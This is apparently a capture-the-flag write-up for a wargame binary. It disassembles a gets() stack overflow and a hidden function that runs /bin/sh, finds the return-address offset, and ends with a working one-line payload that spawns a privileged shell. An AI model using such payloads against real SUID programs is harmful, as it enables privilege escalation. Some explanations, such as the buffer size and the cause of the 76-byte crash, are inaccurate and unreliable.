# Assembly Analysis for level1

## 1. `main` Function — Buffer & `gets()`

```assembly
0x08048480 <+0>:    push   ebp
0x08048481 <+1>:    mov    ebp,esp
0x08048483 <+3>:    and    esp,0xfffffff0
0x08048486 <+6>:    sub    esp,0x50
0x08048489 <+9>:    lea    eax,[esp+0x10]
0x0804848d <+13>:   mov    DWORD PTR [esp],eax
0x08048490 <+16>:   call   0x8048340 <gets@plt>
0x08048495 <+21>:   leave
0x08048496 <+22>:   ret
```

- `sub esp,0x50` reserves `0x50` (= **80**) bytes of stack space for a local buffer.
- The buffer's address is loaded into `eax` and passed to `gets()`.
- `gets()` reads input from stdin with **no length check**, so more than 80 bytes
  of input overflows the buffer and overwrites adjacent stack data, including
  the saved return address.
- No other function is called from `main`.

## 2. Hidden Function (`run`)

```text
(gdb) info function
...
0x08048444  run     <-- not called anywhere in main
```

- `info function` lists all functions in the binary.
- `run` exists in the binary but is never called by `main`, suggesting it must
  be reached another way (e.g. by hijacking the return address).

## 3. `run` Function — Shell Execution

```assembly
0x08048444 <+0>:    push   ebp
0x08048445 <+1>:    mov    ebp,esp
0x08048447 <+3>:    sub    esp,0x18
0x0804844a <+6>:    mov    eax,ds:0x80497c0
0x0804844f <+11>:   mov    edx,eax
0x08048451 <+13>:   mov    eax,0x8048570
0x08048456 <+18>:   mov    DWORD PTR [esp+0xc],edx
0x0804845a <+22>:   mov    DWORD PTR [esp+0x8],0x13
0x08048462 <+30>:   mov    DWORD PTR [esp+0x4],0x1
0x0804846a <+38>:   mov    DWORD PTR [esp],eax
0x0804846d <+41>:   call   0x8048350 <fwrite@plt>
0x08048472 <+46>:   mov    DWORD PTR [esp],0x8048584
0x08048479 <+53>:   call   0x8048360 <system@plt>
0x0804847e <+58>:   leave
0x0804847f <+59>:   ret
```

- `run` first calls `fwrite()` (prints a message), then loads `0x8048584` as the
  argument to `system()`.

```text
(gdb) x/s 0x8048584
0x8048584: "/bin/sh"
```

- The string at that address is `"/bin/sh"`.
- So `run()` executes `system("/bin/sh")`, spawning a shell with the current
  binary's privileges (SUID → `level2`).

## 4. Finding the EIP Offset

```text
$ python -c 'print "B"*80' > /tmp/payload
(gdb) r < /tmp/payload
Program received signal SIGSEGV, Segmentation fault.
0x42424242 in ?? ()
```

- 80 bytes of `B` (`0x42`) fully overwrite the saved return address: EIP becomes
  `0x42424242`.

```text
$ python -c 'print "B"*76' > /tmp/payload
(gdb) r < /tmp/payload
Program received signal SIGILL, Illegal instruction.
0xb7e45400 in __libc_start_main () from /lib/i386-linux-gnu/libc.so.6
```

- With 76 bytes, EIP is **not** `0x42424242` anymore (the return address itself
  is untouched), but the saved `ebp` was partially corrupted, causing an
  illegal instruction after `ret` instead of a clean return.
- This confirms the saved return address starts exactly at **offset 76**.

## 5. Building the Exploit Payload

```text
$ python -c 'print "B"*76+"\x44\x84\x04\x08"' > /tmp/payload
```

- 76 padding bytes + the address of `run` (`0x08048444`) written in
  little-endian (`\x44\x84\x04\x08`).
- This overwrites the saved return address with `run`'s address, so when
  `main` executes `ret`, control jumps to `run` instead of returning normally.

## 6. Execution

```text
$ cat /tmp/payload - | ./level1
Good... Wait what?
whoami
level2
```

- `cat payload -` sends the payload first, then keeps stdin open for
  interactive commands.
- `run()` executes, spawning a shell with `level2` privileges.

## Conclusion

`level1` reads user input into an 80-byte stack buffer using `gets()`, which
performs no bounds checking. By overflowing the buffer with exactly 76 padding
bytes followed by the address of the unused `run()` function (little-endian),
the saved return address is overwritten. When `main` returns, execution jumps
to `run()`, which calls `system("/bin/sh")`, granting a shell with `level2`
privileges.

**Exploit:**
```bash
python -c 'print "B"*76+"\x44\x84\x04\x08"' > /tmp/payload
cat /tmp/payload - | ./level1
```
